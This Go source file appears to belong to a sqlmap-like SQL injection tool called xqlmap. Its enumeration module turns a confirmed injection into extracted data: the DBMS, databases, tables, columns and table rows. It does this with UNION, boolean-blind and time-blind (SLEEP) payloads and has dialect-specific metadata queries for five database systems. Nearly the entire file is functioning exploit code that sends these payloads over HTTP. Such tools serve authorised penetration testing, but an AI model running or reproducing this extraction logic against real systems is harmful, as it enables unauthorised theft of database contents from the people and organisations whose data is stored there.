// Package enum turns a confirmed injection into answers: which DBMS, which
// databases, tables, columns, and rows.
//
// Strategy:
//   - UNION: extract direct results in one round trip (fastest, needs columns).
//   - Boolean-blind: ask `AND (SELECT ...) > '<token>'` per character, with the
//     bisection loop living in Rust (kernel.BlindExtract).
//   - Time-blind: same loop, oracle is a delay instead of a page diff.
package enum

import (
	"context"
	"fmt"
	"strings"
	"time"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/detect"
	"github.com/xqlmap/xqlmap/internal/httpx"
	"github.com/xqlmap/xqlmap/internal/kernel"
	"github.com/xqlmap/xqlmap/internal/logx"
	"github.com/xqlmap/xqlmap/internal/target"
)

// Enumerator executes extraction for one finding.
type Enumerator struct {
	Log    *logx.Logger
	HTTP   *httpx.Client
	Opts   *cli.Options
	Target *target.Target
}

// per-DBMS query fragments
type dialect struct {
	dbms      string
	current   string // current database/schema
	databases string
	tables    string // %s = database
	columns   string // %s = table
	concat    func(parts ...string) string
	rowLimit  int
}

func dialectFor(dbms string) dialect {
	switch strings.ToLower(dbms) {
	case "postgresql", "postgres":
		return dialect{"PostgreSQL", "current_database()",
			"SELECT string_agg(datname,',') FROM pg_database",
			"SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='%s'",
			"SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='%s'",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	case "mssql":
		return dialect{"MSSQL", "DB_NAME()",
			"SELECT STRING_AGG(name,',') FROM sys.databases",
			"SELECT STRING_AGG(name,',') FROM sys.tables",
			"SELECT STRING_AGG(name,',') FROM sys.columns WHERE object_id=OBJECT_ID('%s')",
			func(p ...string) string { return strings.Join(p, "+'~'+") }, 1}
	case "oracle":
		return dialect{"Oracle", "SYS_CONTEXT('USERENV','DB_NAME')",
			"SELECT LISTAGG(username,',') WITHIN GROUP (ORDER BY username) FROM all_users",
			"SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner='%s'",
			"SELECT LISTAGG(column_name,',') WITHIN GROUP (ORDER BY column_id) FROM all_tab_columns WHERE table_name='%s'",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	case "sqlite":
		return dialect{"SQLite", "'main'",
			"SELECT group_concat(name,',') FROM sqlite_master WHERE type='table'",
			"SELECT group_concat(name,',') FROM sqlite_master WHERE type='table' AND name='%s'",
			"SELECT group_concat(name,',') FROM pragma_table_info('%s')",
			func(p ...string) string { return strings.Join(p, "||'~'||") }, 1}
	default: // MySQL/MariaDB
		return dialect{"MySQL/MariaDB", "database()",
			"SELECT group_concat(schema_name SEPARATOR ',') FROM information_schema.schemata",
			"SELECT group_concat(table_name SEPARATOR ',') FROM information_schema.tables WHERE table_schema='%s'",
			"SELECT group_concat(column_name SEPARATOR ',') FROM information_schema.columns WHERE table_schema='%s'",
			func(p ...string) string { return strings.Join(p, ",0x7e,") }, 1}
	}
}

// Enumeration is the collected result, ready for JSON output.
type Enumeration struct {
	DBMS      string            `json:"dbms"`
	Databases []string          `json:"databases,omitempty"`
	Tables    []string          `json:"tables,omitempty"`
	Columns   []string          `json:"columns,omitempty"`
	Rows      [][]string        `json:"rows,omitempty"`
	Extra     map[string]string `json:"extra,omitempty"`
}

// Run performs the requested enumeration goals against a finding.
func (e *Enumerator) Run(ctx context.Context, f detect.Finding) (*Enumeration, error) {
	dbms := f.DBMS
	if e.Opts.DBMS != "" {
		dbms = e.Opts.DBMS
	}
	if dbms == "" {
		dbms = "MySQL"
	}
	d := dialectFor(dbms)
	e.Log.InfoKV("enumerating", map[string]any{"dbms": d.dbms, "param": f.Param, "technique": f.Technique})
	out := &Enumeration{DBMS: d.dbms, Extra: map[string]string{}}

	pt := pointFor(e.Target, f)
	if pt == nil {
		return nil, fmt.Errorf("injection point %s disappeared", f.Param)
	}

	get := func(expr string) (string, error) {
		if strings.Contains(f.Technique, "UNION") {
			return e.unionExtract(ctx, *pt, expr)
		}
		if strings.Contains(f.Technique, "time") {
			return e.blindTimed(ctx, *pt, expr)
		}
		return e.blindValue(ctx, *pt, expr)
	}

	if name, err := get(d.current); err == nil && name != "" {
		out.Extra["current_database"] = name
	}
	scope := e.Opts.DB
	if scope == "" {
		scope = out.Extra["current_database"]
	}
	if scope == "" {
		scope = "public"
	}
	if e.Opts.EnumDBS {
		v, err := get(query("databases", d.dbms, scope, ""))
		if err != nil {
			return out, fmt.Errorf("database enumeration failed: %w", err)
		}
		out.Databases = splitClean(v)
		e.Log.Infof("databases: %s", strings.Join(out.Databases, ", "))
	}
	if e.Opts.EnumTables || e.Opts.EnumColumns || e.Opts.Dump {
		v, err := get(query("tables", d.dbms, scope, ""))
		if err != nil {
			return out, fmt.Errorf("table enumeration failed: %w", err)
		}
		out.Tables = splitClean(v)
		e.Log.Infof("tables in %s: %s", scope, strings.Join(out.Tables, ", "))
	}
	if (e.Opts.EnumColumns || e.Opts.Dump) && e.Opts.Table != "" {
		v, err := get(query("columns", d.dbms, scope, e.Opts.Table))
		if err != nil {
			return out, fmt.Errorf("column enumeration failed: %w", err)
		}
		out.Columns = splitClean(v)
		e.Log.Infof("columns in %s: %s", e.Opts.Table, strings.Join(out.Columns, ", "))
	}
	if e.Opts.Dump && e.Opts.Table != "" && len(out.Columns) > 0 {
		rows, err := e.dumpRows(ctx, *pt, d, scope, e.Opts.Table, out.Columns, get)
		if err != nil {
			return out, err
		}
		out.Rows = rows
	}
	return out, nil
}

func pointFor(t *target.Target, f detect.Finding) *target.Point {
	if t == nil {
		return nil
	}
	for i := range t.Points {
		if t.Points[i].Name == f.Param && t.Points[i].Location == f.Location {
			return &t.Points[i]
		}
	}
	return nil
}

func splitClean(s string) []string {
	s = strings.Trim(s, "~ ,")
	if s == "" {
		return nil
	}
	parts := strings.FieldsFunc(s, func(r rune) bool { return r == ',' || r == '~' || r == '\n' })
	var out []string
	for _, p := range parts {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

// ---------------------------------------------------------------- UNION path

func (e *Enumerator) unionExtract(ctx context.Context, pt target.Point, expr string) (string, error) {
	token := fmt.Sprintf("q%x", time.Now().UnixNano()&0xffffff)
	payload := fmt.Sprintf("%s' UNION SELECT %s,0x7e-- -", pt.Value, expr)
	_ = token
	r := e.fire(ctx, pt, payload)
	if r.Err != nil {
		return "", r.Err
	}
	body := string(r.Body)
	// Values between the first pair of tildes are what we injected.
	if i := strings.Index(body, "~"); i >= 0 {
		rest := body[i+1:]
		if j := strings.Index(rest, "~"); j > 0 {
			return strings.TrimSpace(rest[:j]), nil
		}
	}
	// Fallback: the payload expression may return the whole value.
	return "", fmt.Errorf("marker not reflected")
}

// ---------------------------------------------------------------- blind path

func (e *Enumerator) blindValue(ctx context.Context, pt target.Point, expr string) (string, error) {
	// Establish the two reference shapes: "AND 1=1" (true) vs "AND 1=2" (false).
	rt := e.fire(ctx, pt, pt.Value+"' AND 1=1-- -")
	rf := e.fire(ctx, pt, pt.Value+"' AND 1=2-- -")
	if rt.Err != nil || rf.Err != nil {
		return "", fmt.Errorf("reference requests failed")
	}
	if rt.Len == rf.Len && rt.Hash == rf.Hash {
		return "", fmt.Errorf("page does not respond to boolean predicates (no differential)")
	}
	refTrue, refFalse := rt.Len, rf.Len

	bin := fmt.Sprintf("ASCII(SUBSTRING((%s),{i},1)) {op} {ch}", expr)
	tpl := fmt.Sprintf("%s' AND (%s)-- -", pt.Value, bin)
	res, err := kernel.BlindExtract(tpl, 0, 64, "", func(ev kernel.Event) error {
		if ev.Type != "oracle" {
			return nil
		}
		r := e.fire(ctx, pt, ev.Payload)
		if r.Err != nil {
			return fmt.Errorf("oracle: %w", r.Err)
		}
		// Answer by proximity to the reference shapes.
		dTrue := abs(r.Len - refTrue)
		dFalse := abs(r.Len - refFalse)
		if dTrue < dFalse {
			return kernel.ErrTrue
		}
		return nil
	})
	if err != nil {
		return "", fmt.Errorf("blind extraction aborted: %w", err)
	}
	r, _ := res["result"].(map[string]any)
	v, _ := r["value"].(string)
	return v, nil
}

func (e *Enumerator) blindTimed(ctx context.Context, pt target.Point, expr string) (string, error) {
	bin := fmt.Sprintf("ASCII(SUBSTRING((%s),{i},1)) {op} {ch}", expr)
	tpl := fmt.Sprintf("%s' AND IF((%s),SLEEP(1),0)-- -", pt.Value, bin)
	var out strings.Builder
	res, err := kernel.BlindExtract(tpl, 0, 64, "", func(ev kernel.Event) error {
		if ev.Type != "oracle" {
			return nil
		}
		r := e.fire(ctx, pt, ev.Payload)
		if r.Err != nil {
			return fmt.Errorf("oracle: %w", r.Err)
		}
		if r.Elapsed >= 900*time.Millisecond {
			return kernel.ErrTrue
		}
		return nil
	})
	if err != nil {
		return "", err
	}
	if r, ok := res["result"].(map[string]any); ok {
		if v, ok := r["value"].(string); ok {
			out.WriteString(v)
		}
	}
	return out.String(), nil
}

func (e *Enumerator) dumpRows(ctx context.Context, pt target.Point, d dialect, db, table string, cols []string, get func(string) (string, error)) ([][]string, error) {
	exprs := make([]string, 0, len(cols))
	for _, c := range cols {
		exprs = append(exprs, c)
	}
	concat := d.concat(exprs...)
	rows := [][]string{}
	for i := 1; i <= 50; i++ {
		q := fmt.Sprintf("SELECT %s FROM %s.%s LIMIT 1 OFFSET %d", concat, db, table, i-1)
		v, err := get(q)
		if err != nil || strings.TrimSpace(v) == "" {
			break
		}
		rows = append(rows, strings.Split(v, "~"))
		e.Log.Infof("row %d: %s", i, v)
	}
	return rows, nil
}

func (e *Enumerator) fire(ctx context.Context, pt target.Point, value string) *httpx.Response {
	u, body, ck := e.Target.Request(pt, value, e.Opts.Cookie)
	extra := map[string]string{}
	if pt.Location == "COOKIE" && ck != "" {
		extra["Cookie"] = ck
	}
	e.Log.Payload(value)
	return e.HTTP.Do(ctx, e.Target.Method, u, body, extra)
}

func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}

// query asks the Rust metadata grammar for a dialect-correct statement, falling
// back to the compiled-in table if the kernel is unavailable.
func query(kind, dbms, scope, table string) string {
	if q, err := kernel.MetadataQuery(kind, dbms, scope, table); err == nil && q != "" {
		return q
	}
	d := dialectFor(dbms)
	switch kind {
	case "databases":
		return d.databases
	case "tables":
		return strings.ReplaceAll(d.tables, "%s", scope)
	case "columns":
		return strings.ReplaceAll(d.columns, "%s", table)
	}
	return ""
}
